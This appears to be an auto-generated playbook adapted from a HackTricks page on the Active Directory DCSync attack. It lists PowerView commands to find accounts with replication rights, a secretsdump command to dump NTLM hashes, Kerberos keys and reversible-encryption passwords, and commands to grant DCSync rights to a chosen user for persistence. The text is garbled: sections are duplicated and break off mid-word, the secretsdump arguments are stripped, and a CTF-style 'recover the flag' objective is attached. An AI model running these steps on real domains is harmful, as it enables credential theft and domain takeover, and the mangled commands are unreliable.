# DCSync

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3EF20B53C47F61D7`
> Repository: shishirsub10/hacktricks
> Original path: windows-hardening/active-directory-methodology/dcsync.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/dcsync.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

The DCSync permission implies having these permissions over the domain itself: DS-Replication-Get-Changes, Replicating Directory Changes All and Replicating Directory Changes In Filtered Set. Important Notes about DCSync: The DCSync attack simulates the behavior of a Domain Controller and asks other Domain Controllers to replicate information using the Directory Replication Service Remote Protocol (MS-DRSR). Because MS-DRSR is a valid and necessary function of Active Directory, it cannot be turned off or disabled. By default only Domain Admins, Enterprise Admins, Administrators, and Domain Controllers groups have the required privileges. If any account passwords are stored with reversible en

## Concept

The DCSync permission implies having these permissions over the domain itself: DS-Replication-Get-Changes, Replicating Directory Changes All and Replicating Directory Changes In Filtered Set. Important Notes about DCSync: The DCSync attack simulates the behavior of a Domain Controller and asks other Domain Controllers to replicate information using the Directory Replication Service Remote Protocol (MS-DRSR). Because MS-DRSR is a valid and necessary function of Active Directory, it cannot be turned off or disabled. By default only Domain Admins, Enterprise Admins, Administrators, and Domain Controllers groups have the required privileges. If any account passwords are stored with reversible en

## Objective

Reproduce the documented solution for DCSync and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Exploit Remotely
- Persistence
- Persistence (command 2)

## Phases

### enumeration: Enumeration

Check who has these permissions using powerview:

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{($_.ObjectType -match 'replication-get') -or ($_.ActiveDirectoryRights -match 'GenericAll') -or ($_.ActiveDirectoryRights -match 'WriteDacl')}
```

### exploitation: Exploit Remotely

just-dc generates 3 files: one with the NTLM hashes one with the the Kerberos keys one with cleartext passwords from the NTDS for any accounts set with reversible encryption enabled. You can get users with reversible encryption with Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} |select samaccountname,useraccountcontrol

**Expected:** secretsdump.py -just-dc :@ -outputfile dcsync_hashes
[-just-dc-user ] #To get only of that user
[-pwd-last-set] #To see when each account's password was last changed
[-history] #To dump password history, may be helpful for offline password cracking

### post_exploitation: Persistence

If you are a domain admin, you can grant this permissions to any user with the help of powerview: Then, you can check if the user was correctly assigned the 3 privileges looking for them in the output of (you should be able to see the names of the privileges inside the "ObjectType" field):

```bash
Add-ObjectAcl -TargetDistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -PrincipalSamAccountName username -Rights DCSync -Verbose
```

### post_exploitation: Persistence (command 2)

If you are a domain admin, you can grant this permissions to any user with the help of powerview: Then, you can check if the user was correctly assigned the 3 privileges looking for them in the output of (you should be able to see the names of the privileges inside the "ObjectType" field):

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{$_.IdentityReference -match "student114"}
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `windows-hardening/active-directory-methodology/dcsync.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/windows-hardening/active-directory-methodology/dcsync.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
